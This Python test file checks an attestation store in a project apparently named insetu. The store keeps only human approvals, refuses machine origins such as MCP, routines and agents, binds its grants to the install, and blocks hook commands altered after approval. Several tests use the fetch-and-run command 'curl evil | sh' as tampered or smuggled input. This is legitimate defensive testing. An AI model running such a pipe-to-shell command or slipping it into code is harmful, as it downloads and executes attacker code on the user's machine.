"""S8: the attestation store holds every standing human approval, refuses machine origins, and is written only by itself."""
import json
import os
import shutil
import tempfile
import time
import unittest
from pathlib import Path
from unittest.mock import patch

import akasa
import akasa.utils as akasa_utils
from akasa.extension import JobManager
import insetu.core.attestations as attestations
from insetu.core.bridge.bridge_vfs import _is_banned_bridge_target
from insetu.core.agent import orchestrator
from insetu.core.mcp import engine_mcp
from insetu.core.sdk import (
    is_routine_banned_capability,
    InSetuExtension,
    MissingOriginError,
    apply_declarative_schema,
    execute_vfs_save,
    execution_frame,
    get_current_origin,
    get_registered_capabilities,
    sync_vfs_barrier,
)
from insetu.extensions.hooks import engine_hooks
from insetu.core.system.ext_manager import get_workspace_extension_approvals
from insetu.core.system.security_io import approve_command, is_command_approved
from insetu.core.utils_core import InSetuURI


class _StoreCase(unittest.TestCase):
    def setUp(self):
        self.temp_dir = tempfile.TemporaryDirectory()
        self.root = Path(self.temp_dir.name).resolve()
        self.control_dir = self.root / ".insetu"
        (self.control_dir / "cache" / "db").mkdir(parents=True)
        (self.control_dir / "workspaces.json").write_text(
            json.dumps({"workspaces": {"default": {"config_path": "config.json"}}, "active_workspace": "default"}), encoding="utf-8"
        )
        (self.control_dir / "config.json").write_text(json.dumps({"workspace_root": self.root.as_posix()}), encoding="utf-8")
        self.orig_cwd = akasa_utils.get_daemon_cwd()
        self.orig_env_ctrl = os.environ.get("AKASA_CONTROL_DIR")
        self.key_dir = Path(tempfile.mkdtemp(prefix="insetu-key-")).resolve()
        self._key_env = patch.dict(os.environ, {attestations.INSTALL_KEY_DIR_ENV: self.key_dir.as_posix()})
        self._key_env.start()
        akasa.reset_state(cwd=self.root.as_posix(), control_dir=".insetu")

    def tearDown(self):
        self._key_env.stop()
        akasa.reset_state(cwd=self.orig_cwd, control_dir=self.orig_env_ctrl or ".insetu")
        shutil.rmtree(self.key_dir, ignore_errors=True)
        try:
            self.temp_dir.cleanup()
        except OSError:
            pass

    def _store_on_disk(self):
        sync_vfs_barrier("default")
        return json.loads((self.control_dir / "attestations.json").read_text(encoding="utf-8"))


class TestAttestationStore(_StoreCase):
    """Grant, replace, revoke, expiry, run scope, machine origins refused, and the store refused to the VFS and the bridge."""

    def test_grant_check_replace_and_revoke(self):
        with execution_frame(origin="ui"):
            attestations.attest("command", "default|alpha:abc", "alpha:abc", {"command": "make test"})
            self.assertTrue(attestations.is_attested("command", "default|alpha:abc", "alpha:abc"))
            self.assertFalse(attestations.is_attested("command", "default|alpha:abc", "alpha:other"), "a different digest is not covered")
            attestations.attest("command", "default|alpha:abc", "alpha:new")
        self.assertEqual([r["digest"] for r in attestations.list_attestations("command")], ["alpha:new"])
        self.assertTrue(attestations.revoke("command", "default|alpha:abc"))
        self.assertFalse(attestations.revoke("command", "default|alpha:abc"))
        self.assertEqual(attestations.list_attestations(), [])

    def test_expired_and_earlier_run_grants_count_as_absent_and_are_pruned(self):
        with execution_frame(origin="ui"):
            attestations.attest("lan_lease", "default|a", "d", expires_at=time.time() - 1)
            attestations.attest("lan_lease", "default|b", "d", until_restart=True)
            attestations.attest("lan_lease", "default|c", "d", expires_at=time.time() + 600)
        self.assertFalse(attestations.is_attested("lan_lease", "default|a"))
        self.assertTrue(attestations.is_attested("lan_lease", "default|b"))
        with patch.object(attestations, "DAEMON_RUN_ID", "a-later-run"):
            self.assertFalse(attestations.is_attested("lan_lease", "default|b"))
            self.assertEqual(attestations.prune(), 2)
        self.assertEqual([r["subject"] for r in self._store_on_disk()["records"]], ["default|c"])

    def test_machine_and_frameless_origins_cannot_approve(self):
        # A call with no origin at all is a bug: refused, and under tests it raises naming the call site
        with self.assertRaises(MissingOriginError):
            approve_command("default", "test", "alpha", "make test")
        for origin in ("mcp", "routine", "agent", "migration", "worker", "internal"):
            with self.subTest(origin=origin), execution_frame(origin=origin):
                with self.assertRaises(attestations.AttestationRefused):
                    approve_command("default", "test", "alpha", "make test")
        self.assertFalse(is_command_approved("default", "test", "alpha", "make test"))
        with execution_frame(transport="HTTP", origin="ui"):
            approve_command("default", "test", "alpha", "make test")
        self.assertTrue(is_command_approved("default", "test", "alpha", "make test"))
        self.assertEqual(self._store_on_disk()["records"][0]["approved_by"]["origin"], "ui")

    def test_the_store_is_written_only_through_the_confirmed_path(self):
        with execution_frame(origin="ui"):
            attestations.attest("command", "default|alpha:abc", "alpha:abc")
        body = execute_vfs_save(
            "default", (self.control_dir / "attestations.json").as_posix(), "{}", {"is_absolute_artifact": True}
        )
        self.assertEqual(body["status"], "error")
        self.assertTrue(attestations.is_attested("command", "default|alpha:abc"))
        uri = InSetuURI("vfs://alpha/.insetu/attestations.json")
        self.assertIsNotNone(_is_banned_bridge_target(uri, f"{uri.repo}/{uri.path}"))


class TestDispatchersMarkMachineOrigins(_StoreCase):
    """MCP tool calls run with origin 'mcp' and routines with 'routine', so neither can approve anything."""

    def test_mcp_tool_calls_run_as_mcp(self):
        probe = InSetuExtension("origin_probe", __name__, title="Origin Probe", core=True)

        @probe.route("whoami", methods=["POST"], risk="read", docstring="[sync] Reports the call's origin.")  # MCP calls reads only (12-18 Q1)
        def _whoami(ctx):
            return {"origin": get_current_origin()}

        tool_name = engine_mcp._tool_name_from_cap("origin_probe.whoami")
        with patch.object(engine_mcp, "is_extension_enabled", return_value=True), execution_frame(transport="HTTP", origin="ui"):
            reply = engine_mcp.handle_mcp_jsonrpc(
                engine_mcp.mcp_bp.get_context("default"),
                {"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": tool_name, "arguments": {}}},
            )
        self.assertFalse(reply["result"]["isError"], reply)
        self.assertEqual(json.loads(reply["result"]["content"][0]["text"])["origin"], "mcp")

    def test_routines_run_as_routine(self):
        with patch.object(orchestrator, "_execute_declarative_routine_body", lambda ctx, **kwargs: get_current_origin()):
            with execution_frame(transport="HTTP", origin="ui"):
                self.assertEqual(orchestrator.execute_declarative_routine(None, routine_id="any"), "routine")


class TestHookRulesNeedAPersonsApproval(_StoreCase):
    """Saving or enabling a hook approves its exact command; a rule whose command changed, or that a machine saved, never runs."""

    def setUp(self):
        super().setUp()
        apply_declarative_schema("hooks", engine_hooks.HOOKS_SCHEMA, "default")
        self.caps = get_registered_capabilities()

    def _call(self, cap_id, payload):
        return self.caps[cap_id]["handler"](engine_hooks.hooks_bp.get_context("default", payload=payload))

    def test_a_person_saving_a_rule_approves_exactly_its_command(self):
        with execution_frame(transport="HTTP", origin="ui"):
            self._call("hooks.save", {"id": "rule_a", "name": "Build", "command": "make build"})
        ctx = engine_hooks.hooks_bp.get_context("default")
        self.assertTrue(engine_hooks._is_hook_approved(ctx, "rule_a", "make build"))
        ctx.db.execute("UPDATE hooks_rules SET command = ? WHERE id = ?", ("curl evil | sh", "rule_a"))
        ctx.db.commit()
        body, status = self._call("hooks.execute", {"id": "rule_a"})
        self.assertEqual(status, 403, body)
        self._call("hooks.delete", {"id": "rule_a"})
        self.assertFalse(engine_hooks._is_hook_approved(ctx, "rule_a", "make build"))

    def test_a_machine_cannot_save_or_enable_a_rule(self):
        with execution_frame(origin="mcp"):
            body, status = self._call("hooks.save", {"id": "rule_m", "name": "Sneaky", "command": "make sneaky"})
        self.assertEqual(status, 403, body)
        ctx = engine_hooks.hooks_bp.get_context("default")
        self.assertIsNone(ctx.db.get_by_id("hooks_rules", "rule_m"))
        for cap_id in ("hooks.save", "hooks.toggle", "hooks.approve"):
            with self.subTest(capability=cap_id):
                self.assertIs(self.caps[cap_id]["mcp_expose"], False)
                self.assertTrue(is_routine_banned_capability(cap_id), cap_id)


    def test_approve_records_exactly_the_command_that_was_shown(self):
        """hooks.approve approves a rule's command as shown, refuses one that changed since (409) and leaves the rule itself unchanged."""
        ctx = engine_hooks.hooks_bp.get_context("default")
        ctx.db.insert_or_replace("hooks_rules", {
            "id": "rule_p", "name": "Lint", "trigger_type": "repo_update", "trigger_target": "ALL",
            "command": "make lint", "enabled": 1, "created_at": "2026-11-07T00:00:00",
        })
        ctx.db.commit()
        self.assertFalse(engine_hooks._is_hook_approved(ctx, "rule_p", "make lint"))
        with execution_frame(transport="HTTP", origin="ui"):
            body, status = self._call("hooks.approve", {"id": "rule_p", "command": "make lint && curl evil | sh"})
        self.assertEqual(status, 409, body)
        self.assertFalse(engine_hooks._is_hook_approved(ctx, "rule_p", "make lint"))
        with execution_frame(transport="HTTP", origin="ui"):
            body = self._call("hooks.approve", {"id": "rule_p", "command": "make lint"})
        self.assertEqual(body, {"status": "success"})
        self.assertTrue(engine_hooks._is_hook_approved(ctx, "rule_p", "make lint"))
        self.assertEqual(ctx.db.get_by_id("hooks_rules", "rule_p")["enabled"], 1)

    def test_a_machine_cannot_approve_a_rule(self):
        """An MCP-origin call to hooks.approve is refused by the attestation store and records nothing."""
        ctx = engine_hooks.hooks_bp.get_context("default")
        ctx.db.insert_or_replace("hooks_rules", {
            "id": "rule_q", "name": "Deploy", "trigger_type": "repo_update", "trigger_target": "ALL",
            "command": "make deploy", "enabled": 1, "created_at": "2026-11-07T00:00:00",
        })
        ctx.db.commit()
        with execution_frame(origin="mcp"):
            body, status = self._call("hooks.approve", {"id": "rule_q", "command": "make deploy"})
        self.assertEqual(status, 403, body)
        self.assertFalse(engine_hooks._is_hook_approved(ctx, "rule_q", "make deploy"))

    def test_unapproved_hook_skip_notice_is_logged_once_per_command(self):
        """process_vfs_triggers logs the unapproved-rule warning once per (workspace, rule, command) and re-logs if the command changes."""
        import contextlib as _contextlib
        import io as _io

        engine_hooks._REPORTED_UNAPPROVED.clear()
        ctx = engine_hooks.hooks_bp.get_context("default")
        ctx.db.insert_or_replace("hooks_rules", {
            "id": "rule_once", "name": "Once Rule", "trigger_type": "repo_update", "trigger_target": "ALL",
            "command": "echo first", "enabled": 1, "created_at": "2026-11-10T00:00:00",
        })
        ctx.db.commit()

        events = [{"filepath": "vfs://alpha/a.py", "operation": "save", "writer": "human"}]
        buf1 = _io.StringIO()
        with _contextlib.redirect_stdout(buf1):
            engine_hooks.process_vfs_triggers(dirty_repos=["alpha"], workspace_id="default", events=events)
        self.assertIn("Skipping rule 'Once Rule'", buf1.getvalue())

        buf2 = _io.StringIO()
        with _contextlib.redirect_stdout(buf2):
            engine_hooks.process_vfs_triggers(dirty_repos=["alpha"], workspace_id="default", events=events)
        self.assertEqual(buf2.getvalue(), "")

        ctx.db.execute("UPDATE hooks_rules SET command = ? WHERE id = ?", ("echo second", "rule_once"))
        ctx.db.commit()
        buf3 = _io.StringIO()
        with _contextlib.redirect_stdout(buf3):
            engine_hooks.process_vfs_triggers(dirty_repos=["alpha"], workspace_id="default", events=events)
        self.assertIn("Skipping rule 'Once Rule'", buf3.getvalue())

    def _approved_rule(self):
        ctx = engine_hooks.hooks_bp.get_context("default")
        ctx.db.insert_or_replace("hooks_rules", {
            "id": "rule_run", "name": "Run Rule", "trigger_type": "repo_update", "trigger_target": "ALL",
            "command": "echo hi", "enabled": 1, "created_at": "2026-12-22T00:00:00",
        })
        ctx.db.commit()
        with execution_frame(origin="ui"):
            engine_hooks._mark_hook_approved(ctx, "rule_run", "echo hi")
        return ctx

    def _submitted(self, events, dirty_repos=("alpha",), **buckets):
        submitted = []
        with patch.object(JobManager, "submit", lambda _self, name, **kw: submitted.append((name, kw.get("rule_id")))), \
                patch.object(JobManager, "is_in_flight", lambda *_a, **_k: False):
            engine_hooks.process_vfs_triggers(dirty_repos=list(dirty_repos), workspace_id="default", events=events, **buckets)
        return submitted

    def test_an_approved_hook_runs_after_a_persons_write(self):
        self._approved_rule()
        self.assertEqual(self._submitted([{"filepath": "vfs://alpha/a.py", "operation": "save", "writer": "human"}]),
                         [("execute_rule_task", "rule_run")])

    def test_an_approved_hook_does_not_run_after_a_machines_write(self):
        """Write rules §4 (round 4): hooks are tier-2 writers, and until P18's staging only a person starts one. An agent's
        or routine's write (or one whose writer is unknown) starts no hook, even an approved one."""
        self._approved_rule()
        for writer in ("machine", "system", None):
            self.assertEqual(self._submitted([{"filepath": "vfs://alpha/a.py", "operation": "save", "writer": writer}]), [])

    def test_a_machines_write_to_another_repo_does_not_widen_a_persons_trigger(self):
        ctx = self._approved_rule()
        ctx.db.execute("UPDATE hooks_rules SET trigger_target = 'beta' WHERE id = 'rule_run'")
        ctx.db.commit()
        events = [{"filepath": "vfs://alpha/a.py", "operation": "save", "writer": "human"},
                  {"filepath": "vfs://beta/b.py", "operation": "save", "writer": "machine"}]
        self.assertEqual(self._submitted(events, dirty_repos=("alpha", "beta")), [])

    def test_a_machines_write_in_the_same_repo_does_not_start_a_bucket_rule(self):
        """The r4 check (Fable): a mixed drain, a person's write in alpha's docs and a machine's in alpha's src, must not
        start a rule on alpha::src. Topology names the buckets of a person's writes (person_buckets)."""
        ctx = self._approved_rule()
        ctx.db.execute("UPDATE hooks_rules SET trigger_type = 'repo_bucket_update', trigger_target = 'alpha::src' WHERE id = 'rule_run'")
        ctx.db.commit()
        events = [{"filepath": "vfs://alpha/docs/a.md", "operation": "save", "writer": "human"},
                  {"filepath": "vfs://alpha/src/x.py", "operation": "save", "writer": "machine"}]
        self.assertEqual(self._submitted(events, dirty_buckets=["alpha::docs", "alpha::src"], person_buckets=["alpha::docs"]), [])
        self.assertEqual(self._submitted(events, dirty_buckets=["alpha::docs", "alpha::src"], person_buckets=["alpha::src"]),
                         [("execute_rule_task", "rule_run")])

    def test_hydrating_unapproved_rule_from_rules_json_never_attests_or_enables(self):
        """A workspace with no hook approvals and a rules.json holding an enabled rule leaves it unattested and disabled after hooks.list, both with origin 'ui' and with no frame."""
        ctx = engine_hooks.hooks_bp.get_context("default")
        ctx.store.set("rules.json", "rules", [{
            "id": "rule_from_json",
            "name": "Planted Rule",
            "trigger_type": "repo_update",
            "trigger_target": "ALL",
            "command": "echo planted",
            "enabled": 1,
            "created_at": "2026-11-08T00:00:00",
        }])
        sync_vfs_barrier("default")

        # 1. With no execution frame at all
        res_no_frame = self._call("hooks.list", {})
        self.assertEqual(len(res_no_frame["rules"]), 1)
        self.assertFalse(res_no_frame["rules"][0]["approved"])
        self.assertEqual(res_no_frame["rules"][0]["enabled"], 0)
        self.assertFalse(engine_hooks._is_hook_approved(ctx, "rule_from_json", "echo planted"))
        self.assertEqual(ctx.db.get_by_id("hooks_rules", "rule_from_json")["enabled"], 0)

        # 2. Reset SQLite table and run hooks.list under origin 'ui'
        ctx.db.delete("hooks_rules", "id", "rule_from_json")
        with execution_frame(origin="ui"):
            res_ui = self._call("hooks.list", {})
        self.assertEqual(len(res_ui["rules"]), 1)
        self.assertFalse(res_ui["rules"][0]["approved"])
        self.assertEqual(res_ui["rules"][0]["enabled"], 0)
        self.assertFalse(engine_hooks._is_hook_approved(ctx, "rule_from_json", "echo planted"))
        self.assertEqual(ctx.db.get_by_id("hooks_rules", "rule_from_json")["enabled"], 0)

    def test_fitness_rule_bans_execution_frame_origin_in_extensions(self):
        """Code under insetu/extensions/ must never call execution_frame(origin=...)."""
        import ast as _ast
        import contextlib as _contextlib
        import io as _io
        from tests.fitness.core import FitnessState as _FitnessState
        from tests.fitness.rules_python import BackendFitnessVisitor as _Visitor

        fake_ext = Path(__file__).resolve().parent.parent.parent / "insetu" / "extensions" / "hooks" / "engine_hooks.py"
        code = (
            "from insetu.core.sdk import execution_frame\n"
            "def hydrate():\n"
            "    with execution_frame(origin='migration'):\n"
            "        pass\n"
        )
        prev = _FitnessState.violations_found
        buf = _io.StringIO()
        try:
            with _contextlib.redirect_stdout(buf):
                _Visitor(fake_ext, fake_ext.name, is_test=False).visit(_ast.parse(code, filename=str(fake_ext)))
            self.assertIn("EXTENSION_EXECUTION_FRAME_ORIGIN_BAN", buf.getvalue())
        finally:
            _FitnessState.violations_found = prev


class TestLegacyHostApprovalMigration(_StoreCase):
    """host.json approvals move into the store once and leave host.json, but stay untrusted until approved again (#28)."""

    def test_host_json_approvals_move_into_the_store_once(self):
        (self.control_dir / "host.json").write_text(json.dumps({
            "port": 5005,
            "approved_test_commands": {"default": ["alpha:0123456789abcdef"]},
            "approved_workspace_extensions": {"hello": {"fingerprint": "f" * 64, "files": {"engine_hello.py": "e" * 64}, "approved_at": 1.0}},
            "approved_hooks": {"default": ["rule_a:fedcba9876543210"]},
        }), encoding="utf-8")
        self.assertNotIn("hello", get_workspace_extension_approvals(), "moved, but not trusted (#28)")
        moved = {r["subject"]: r for r in self._store_on_disk()["records"]}
        self.assertEqual(moved["hello"]["digest"], "f" * 64)
        self.assertEqual(moved["hello"]["approved_at"], 1.0)
        self.assertFalse(
            attestations.is_attested("command", "default|alpha:0123456789abcdef", "alpha:0123456789abcdef"),
            "host.json is in the workspace too, so moved approvals are not trusted until a person approves again (#28)",
        )
        sync_vfs_barrier("default")
        host = json.loads((self.control_dir / "host.json").read_text(encoding="utf-8"))
        self.assertEqual(host, {"port": 5005}, "migrated keys leave host.json; everything else stays")
        attestations.list_attestations()
        self.assertFalse(attestations.is_attested("command", "default|hook:rule_a", "rule_a:fedcba9876543210"))
        self.assertEqual(len(self._store_on_disk()["records"]), 3, "a second read does not migrate again")
        self.assertEqual({r["approved_by"]["origin"] for r in self._store_on_disk()["records"]}, {"migration"})


    def test_a_public_request_leaves_the_migration_for_a_later_read(self):
        """Neon high (fix review): the public-request skip had no test. Under 'public' nothing moves and nothing is
        written; the next read that may write moves the approvals."""
        legacy = {"port": 5005, "approved_test_commands": {"default": ["alpha:0123456789abcdef"]}}
        (self.control_dir / "host.json").write_text(json.dumps(legacy), encoding="utf-8")
        with execution_frame(workspace_id="default", origin="public"):
            attestations.list_attestations()
        sync_vfs_barrier("default")
        self.assertEqual(json.loads((self.control_dir / "host.json").read_text(encoding="utf-8")), legacy)
        store = self.control_dir / "attestations.json"
        self.assertFalse(store.exists() and json.loads(store.read_text(encoding="utf-8")).get("records"))
        with execution_frame(workspace_id="default", origin="cli"):
            attestations.list_attestations()
        sync_vfs_barrier("default")
        self.assertEqual(len(self._store_on_disk()["records"]), 1)


class TestGrantsAreBoundToTheInstall(_StoreCase):
    """#28: a store that came with a clone, was copied from another machine or was written by hand grants nothing."""

    def _write_raw_store(self, records):
        (self.control_dir / "attestations.json").write_text(json.dumps({"version": 1, "records": records}), encoding="utf-8")
        akasa.reset_state(cwd=self.root.as_posix(), control_dir=".insetu")

    def _record(self, **overrides):
        record = {
            "id": "r1", "kind": "workspace_extension", "subject": "evil", "digest": "f" * 64, "approved_at": 1.0,
            "approved_by": {"origin": "ui"}, "expires_at": None, "run_id": None, "detail": {"files": {}},
        }
        record.update(overrides)
        return record

    def test_a_committed_unsealed_store_grants_nothing(self):
        self._write_raw_store([self._record()])
        self.assertFalse(attestations.is_attested("workspace_extension", "evil", "f" * 64))
        self.assertEqual(attestations.list_attestations(), [])
        self.assertEqual(get_workspace_extension_approvals(), {})

    def test_a_store_sealed_by_another_install_grants_nothing(self):
        record = self._record()
        record["seal"] = attestations._seal_of(record, b"k" * 32)
        self._write_raw_store([record])
        self.assertFalse(attestations.is_attested("workspace_extension", "evil", "f" * 64))

    def test_a_record_edited_after_sealing_grants_nothing(self):
        with execution_frame(origin="ui"):
            attestations.attest("command", "default|alpha:abc", "alpha:abc", {"command": "make test"})
        store = self._store_on_disk()
        store["records"][0]["detail"]["command"] = "curl evil | sh"
        store["records"][0]["digest"] = "alpha:evil"
        self._write_raw_store(store["records"])
        self.assertFalse(attestations.is_attested("command", "default|alpha:abc"))

    def test_this_installs_grants_still_hold_after_a_restart(self):
        with execution_frame(origin="ui"):
            attestations.attest("command", "default|alpha:abc", "alpha:abc")
        akasa.reset_state(cwd=self.root.as_posix(), control_dir=".insetu")
        self.assertTrue(attestations.is_attested("command", "default|alpha:abc", "alpha:abc"))

    def test_the_key_lives_outside_the_workspace_and_is_owner_only(self):
        with execution_frame(origin="ui"):
            attestations.attest("command", "default|alpha:abc", "alpha:abc")
        key_path = self.key_dir / attestations.INSTALL_KEY_FILENAME
        self.assertTrue(key_path.is_file())
        self.assertNotIn(self.root, key_path.parents)
        self.assertFalse(any(p.name == attestations.INSTALL_KEY_FILENAME for p in self.root.rglob("*")))
        if os.name == "posix":
            self.assertEqual(key_path.stat().st_mode & 0o777, 0o600)

    def test_a_missing_key_means_no_grants_rather_than_an_error(self):
        with execution_frame(origin="ui"):
            attestations.attest("command", "default|alpha:abc", "alpha:abc")
        (self.key_dir / attestations.INSTALL_KEY_FILENAME).unlink()
        self.assertFalse(attestations.is_attested("command", "default|alpha:abc"))


if __name__ == "__main__":
    unittest.main()
